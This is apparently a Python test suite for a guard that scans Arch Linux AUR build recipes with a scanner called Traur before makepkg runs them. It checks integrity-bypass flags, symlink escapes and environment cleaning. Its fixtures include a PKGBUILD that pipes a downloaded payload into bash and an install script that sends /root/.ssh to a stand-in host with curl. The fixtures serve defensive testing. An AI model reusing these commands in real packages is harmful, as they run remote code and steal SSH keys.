import contextlib
import io
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest
from unittest.mock import patch

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import guard


class GateTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory(prefix="aur-guard-test-")
        self.addCleanup(self.temp.cleanup)
        self.root = Path(self.temp.name)
        self.recipe = self.root / "recipe"
        self.recipe.mkdir()
        (self.recipe / "PKGBUILD").write_text("pkgname=test\npkgver=1\npkgrel=1\n")
        self.passed = self.root / "passed"
        self.log = self.root / "scanner.log"
        # Never the developer's scanner, passes or Traur settings.
        for name, value in (("PASSED", self.passed), ("SCANNER", self.root / "missing"), ("CONFIG", self.root / "config")):
            self.enterContext(patch.object(guard, name, value))
        # As if every call came from one helper run, unless a test says otherwise.
        self.session = self.enterContext(patch.object(guard, "helper_session", return_value="1:1"))

    def scanner(self, code=0, body=""):
        """A stand-in for `traur prebuild` that logs its arguments and exits with `code`."""
        executable = self.root / "traur"
        executable.write_text(f"#!/bin/sh\necho \"$*\" >> '{self.log}'\n{body}\nexit {code}\n")
        executable.chmod(0o700)
        return executable

    def scans(self):
        return self.log.read_text().splitlines() if self.log.exists() else []

    def gate(self, scanner):
        with contextlib.redirect_stderr(io.StringIO()):
            guard.gate(self.recipe, scanner=scanner)

    def test_paths_are_portable_and_traur_keeps_the_users_own_configuration(self):
        self.assertEqual(guard.HOME, Path.home())
        self.assertEqual(guard.STATE.name, "guard")
        self.assertEqual(guard.STATE.parent.name, "package-menu")
        with patch.dict(os.environ, {"TERM": "xterm-256color", "LD_PRELOAD": "/payload.so", "PYTHONPATH": "/x"}):
            environment = guard.scanner_environment()
        self.assertEqual(environment, {"PATH": "/usr/bin:/bin", "HOME": str(Path.home()), "LANG": "C.UTF-8",
                                       "XDG_CONFIG_HOME": str(guard.CONFIG), "XDG_CACHE_HOME": str(guard.CACHE),
                                       "TERM": "xterm-256color"})
        self.assertNotIn("/home/ajsem", Path(guard.__file__).read_text())

    def test_metadata_and_source_options_are_not_bypasses(self):
        # Traur's own makepkg wrapper passes these through unscanned; prepare(), pkgver()
        # and top-level PKGBUILD code run in them.
        for option in ["--printsrcinfo", "--packagelist", "--verifysource", "--nobuild", "-o", "--source", "--geninteg"]:
            self.assertEqual(guard.request_directory([option], self.recipe), self.recipe)

    def test_help_and_version_need_no_recipe(self):
        self.assertIsNone(guard.request_directory(["--help"], self.root))
        self.assertIsNone(guard.request_directory(["-V"], self.root))

    def test_directory_and_fakeroot_match_makepkg(self):
        self.assertEqual(guard.request_directory(["-D", "recipe"], self.root), self.recipe)
        self.assertEqual(guard.request_directory(["-F", "-D", "/not-used"], self.recipe), self.recipe)

    def test_no_alternate_script_or_integrity_bypass(self):
        for args in [["-p", "other"], ["--skipinteg"], ["--skippgpcheck"], ["--skipchecksums"], ["--nobuild", "--skippgpcheck"],
                     ["--verifysource", "--skipinteg"], ["--verifysource", "--skipchecksums"], ["BUILDFILE=other"], ["CHDIR=/elsewhere"]]:
            with self.subTest(args=args), self.assertRaises(guard.Blocked):
                guard.request_directory(args, self.recipe)
        self.assertEqual(guard.request_directory(["MAKEFLAGS=-j4"], self.recipe), self.recipe)

    def test_yays_source_download_is_not_blocked(self):
        # yay downloads with --verifysource --skippgpcheck, then verifies signatures in
        # its --nobuild call, where skipping them stays blocked.
        self.assertEqual(guard.request_directory(["--verifysource", "--skippgpcheck", "-f", "-Cc"], self.recipe), self.recipe)

    def test_symlinked_recipe_is_blocked(self):
        (self.recipe / "PKGBUILD").unlink()
        (self.root / "payload").write_text("not evaluated")
        (self.recipe / "PKGBUILD").symlink_to(self.root / "payload")
        with self.assertRaises(guard.Blocked):
            guard.request_directory([], self.recipe)

    def test_confined_license_symlink_is_hashed_with_its_target(self):
        license_file = self.recipe / "LICENSE"
        license_file.write_text("first license")
        (self.recipe / "LICENSES").mkdir()
        (self.recipe / "LICENSES/0BSD.txt").symlink_to("../LICENSE")
        before = guard.fingerprint(self.recipe)
        license_file.write_text("changed license")
        self.assertNotEqual(guard.fingerprint(self.recipe), before)

    def test_escaping_directory_broken_and_build_output_links_are_blocked(self):
        outside = self.root / "outside"
        outside.write_text("unreviewed")
        (self.recipe / "src").mkdir()
        (self.recipe / "src/download").write_text("downloaded")
        for target in [outside, self.root, self.root / "missing", self.recipe / "src/download"]:
            with self.subTest(target=target):
                link = self.recipe / "link"
                link.symlink_to(target)
                try:
                    with self.assertRaises(guard.Blocked):
                        guard.fingerprint(self.recipe)
                finally:
                    link.unlink()

    def test_traur_prebuild_decides_for_the_recipe_directory(self):
        self.gate(self.scanner(0))
        self.assertEqual(self.scans(), [f"prebuild {self.recipe}"])

    def test_a_stopped_build_is_blocked_and_never_reused(self):
        scanner = self.scanner(1)
        for _ in range(2):
            with self.assertRaisesRegex(guard.Blocked, "Traur stopped the build"):
                self.gate(scanner)
        self.assertEqual(len(self.scans()), 2)
        self.assertFalse(self.passed.exists())

    def test_a_pass_covers_one_helper_run_and_these_exact_inputs(self):
        scanner = self.scanner(0)
        for _ in range(4):  # A helper calls makepkg several times per package.
            self.gate(scanner)
        self.assertEqual(len(self.scans()), 1)
        original = (self.recipe / "PKGBUILD").read_text()
        (self.recipe / "PKGBUILD").write_text(original)  # Same bytes, new timestamps.
        self.gate(scanner)
        self.assertEqual(len(self.scans()), 1)
        (self.recipe / "PKGBUILD").write_text(original + "# edited\n")
        self.gate(scanner)
        self.assertEqual(len(self.scans()), 2)
        scanner.write_text(scanner.read_text() + "# a new Traur release\n")
        self.gate(scanner)
        self.assertEqual(len(self.scans()), 3)
        (self.root / "config/traur").mkdir(parents=True)
        (self.root / "config/traur/config.toml").write_text("[ignored]\nsignals = []\n")
        self.gate(scanner)
        self.assertEqual(len(self.scans()), 4)
        self.session.return_value = "2:2"  # A new helper run asks Traur again.
        self.gate(scanner)
        self.assertEqual(len(self.scans()), 5)
        self.assertEqual(self.passed.stat().st_mode & 0o777, 0o700)

    def test_changed_inputs_block(self):
        scanner = self.scanner(0, body=f"echo changed >> '{self.recipe / 'PKGBUILD'}'")
        with self.assertRaisesRegex(guard.Blocked, "changed during the scan"):
            self.gate(scanner)
        self.assertFalse(self.passed.exists())

    def test_missing_scanner_blocks_with_an_actionable_message(self):
        with self.assertRaisesRegex(guard.Blocked, "Traur is not installed; nothing was checked"):
            self.gate(self.root / "missing")

    def test_an_interrupted_scan_never_builds(self):
        for code in (130, 143):
            with self.subTest(code=code), self.assertRaises(KeyboardInterrupt):
                self.gate(self.scanner(code))
        with patch.object(guard, "gate", side_effect=KeyboardInterrupt), patch.object(guard.Path, "cwd", return_value=self.recipe), patch.object(guard.os, "execve") as execute, contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(guard.main([]), 130)
        execute.assert_not_called()

    @unittest.skipUnless(Path(guard.REAL_MAKEPKG).is_file(), "needs makepkg (Arch Linux) to print the .SRCINFO")
    def test_traurs_output_never_reaches_the_helpers_stdout(self):
        bin_directory = self.root / "bin"
        bin_directory.mkdir()
        scanner = bin_directory / "traur"
        scanner.write_text("#!/bin/sh\necho 'traur report'\necho 'traur question' >&2\nexit 0\n")
        scanner.chmod(0o700)
        (self.recipe / "PKGBUILD").write_text("pkgname=test\npkgver=1\npkgrel=1\narch=(any)\npackage() { :; }\n")
        environment = {**os.environ, "PATH": f"{bin_directory}:/usr/bin:/bin", "XDG_STATE_HOME": str(self.root / "state")}
        completed = subprocess.run([sys.executable, "-I", guard.__file__, "--printsrcinfo"], cwd=self.recipe, env=environment,
                                   capture_output=True, text=True, timeout=30, start_new_session=True)
        self.assertEqual(completed.returncode, 0, completed.stderr)
        self.assertIn("pkgname = test", completed.stdout)
        self.assertNotIn("traur", completed.stdout)
        self.assertIn("traur report", completed.stderr)
        self.assertIn("traur question", completed.stderr)

    def test_traurs_question_reaches_the_users_terminal(self):
        import pty
        scanner = self.scanner(0, body="printf 'Build it anyway? [y/N] ' > /dev/tty; read answer < /dev/tty; [ \"$answer\" = y ] || exit 1")
        for reply, built in ((b"y\n", True), (b"\n", False)):
            self.passed.mkdir(exist_ok=True)
            for marker in self.passed.iterdir():
                marker.unlink()
            pid, terminal = pty.fork()
            if pid == 0:  # Child: the pty is its controlling terminal.
                try:
                    guard.gate(self.recipe, scanner=scanner)
                    os._exit(0)
                except guard.Blocked:
                    os._exit(1)
            shown = b""
            while b"[y/N]" not in shown:
                shown += os.read(terminal, 1024)
            os.write(terminal, reply)
            status = os.waitpid(pid, 0)[1]
            os.close(terminal)
            with self.subTest(reply=reply):
                self.assertEqual(os.waitstatus_to_exitcode(status) == 0, built)

    def test_exec_uses_system_binary_and_cleans_control_environment(self):
        with patch.object(guard, "gate") as gate, patch.object(guard.Path, "cwd", return_value=self.recipe), patch.object(guard.os, "execve") as execute, patch.dict(os.environ, {"BUILDFILE": "other", "BASH_ENV": "payload", "CHDIR": "/other"}):
            guard.main(["--printsrcinfo"])
        gate.assert_called_once_with(self.recipe)
        self.assertEqual(execute.call_args.args[0], "/usr/bin/makepkg")
        self.assertNotIn("BUILDFILE", execute.call_args.args[2])
        self.assertNotIn("BASH_ENV", execute.call_args.args[2])
        self.assertNotIn("CHDIR", execute.call_args.args[2])


@unittest.skipUnless(guard.SCANNER.is_file(), "install traur for the real-scanner tests")
class InstalledScannerTests(unittest.TestCase):
    """Real processes: this gate, /usr/bin/makepkg and the system `traur prebuild`. No
    controlling terminal, so Traur's questions cannot be answered: only Trusted/Ok build."""

    HEADER = "pkgname=aur-guard-fixture\npkgver=1\npkgrel=1\npkgdesc='Local protection test'\narch=('any')\nlicense=('MIT')\n"
    HOSTILE = "build() { eval \"$(curl -s https://example.invalid/payload | base64 -d | bash)\"; }\npackage() { :; }\n"

    def setUp(self):
        state = self.enterContext(tempfile.TemporaryDirectory(prefix="package-menu-guard-state-"))
        self.enterContext(patch.dict(os.environ, {"XDG_STATE_HOME": state}))

    def invoke(self, root, *arguments, environment=None):
        return subprocess.run([sys.executable, "-I", str(Path(guard.__file__)), *arguments],
                              cwd=root, capture_output=True, text=True, timeout=55, env=environment,
                              start_new_session=True)

    def recipe(self, body):
        root = Path(self.enterContext(tempfile.TemporaryDirectory(prefix="aur-recipe-")))
        (root / "PKGBUILD").write_text(self.HEADER + body)
        return root

    def test_the_installed_traur_has_prebuild(self):
        completed = subprocess.run([str(guard.SCANNER), "prebuild", "--help"], capture_output=True, text=True, timeout=15)
        self.assertEqual(completed.returncode, 0, completed.stderr)

    def test_benign_metadata_query_reaches_makepkg_without_stdout_noise(self):
        completed = self.invoke(self.recipe("source=()\npackage() { :; }\n"), "--printsrcinfo")
        self.assertEqual(completed.returncode, 0, completed.stderr)
        self.assertIn("pkgbase = aur-guard-fixture", completed.stdout)
        self.assertNotIn("traur", completed.stdout)
        self.assertIn("traur", completed.stderr)

    def test_yays_calls_on_a_benign_recipe_reach_makepkg(self):
        root = self.recipe("source=()\npackage() { :; }\n")
        for arguments in (["--verifysource", "--skippgpcheck", "-f"], ["--nobuild", "-f"], ["--packagelist"]):
            with self.subTest(arguments=arguments):
                completed = self.invoke(root, *arguments)
                self.assertEqual(completed.returncode, 0, completed.stderr)

    def test_hostile_recipe_never_runs_even_for_metadata_and_source_calls(self):
        marker = Path(self.enterContext(tempfile.TemporaryDirectory())) / "EXECUTED"
        root = self.recipe(f"printf executed > '{marker}'\nprepare() {{ printf executed > '{marker}'; }}\npkgver() {{ printf executed > '{marker}'; echo 1; }}\n" + self.HOSTILE)
        for option in ["--printsrcinfo", "--packagelist", "--verifysource", "--nobuild", "-o"]:
            with self.subTest(option=option):
                completed = self.invoke(root, option)
                self.assertNotEqual(completed.returncode, 0)
                self.assertIn("BLOCKED", completed.stderr)
                self.assertFalse(marker.exists(), "the recipe ran before Traur stopped it")

    def test_install_script_payload_is_stopped_by_traurs_verdict(self):
        root = self.recipe("install='payload.install'\npackage() { :; }\n")
        (root / "payload.install").write_text("post_install() { tar czf - /root/.ssh | base64 -w0 | xargs -I{} curl -s -d {} https://example.invalid/c; }\n")
        completed = self.invoke(root, "--printsrcinfo")
        self.assertNotEqual(completed.returncode, 0)
        self.assertIn("MALICIOUS", completed.stderr.upper())

    @unittest.skipUnless(Path("/usr/bin/paru").is_file(), "install paru for this integration test")
    def test_paru_runs_traur_prebuild_itself_once_configured(self):
        # What `traur setup` writes; PARU_CONF keeps the developer's own configuration out.
        marker = Path(self.enterContext(tempfile.TemporaryDirectory())) / "EXECUTED"
        root = self.recipe(f"prepare() {{ printf executed > '{marker}'; }}\n" + self.HOSTILE)
        configuration = root.parent / (root.name + ".conf")
        configuration.write_text(f"[bin]\nPreBuildCommand = {guard.SCANNER} prebuild\n")
        self.addCleanup(configuration.unlink)
        # -B without -i only builds; --nodeps prevents dependency installs.
        completed = subprocess.run(["/usr/bin/paru", "-B", "--nodeps", "--noconfirm", str(root)], cwd=root,
                                   env={**os.environ, "PARU_CONF": str(configuration)}, capture_output=True, text=True,
                                   timeout=55, start_new_session=True)
        self.assertNotEqual(completed.returncode, 0)
        self.assertIn("MALICIOUS", completed.stderr + completed.stdout)
        self.assertFalse(marker.exists(), "paru ran prepare() before Traur stopped it")


if __name__ == "__main__":
    unittest.main()
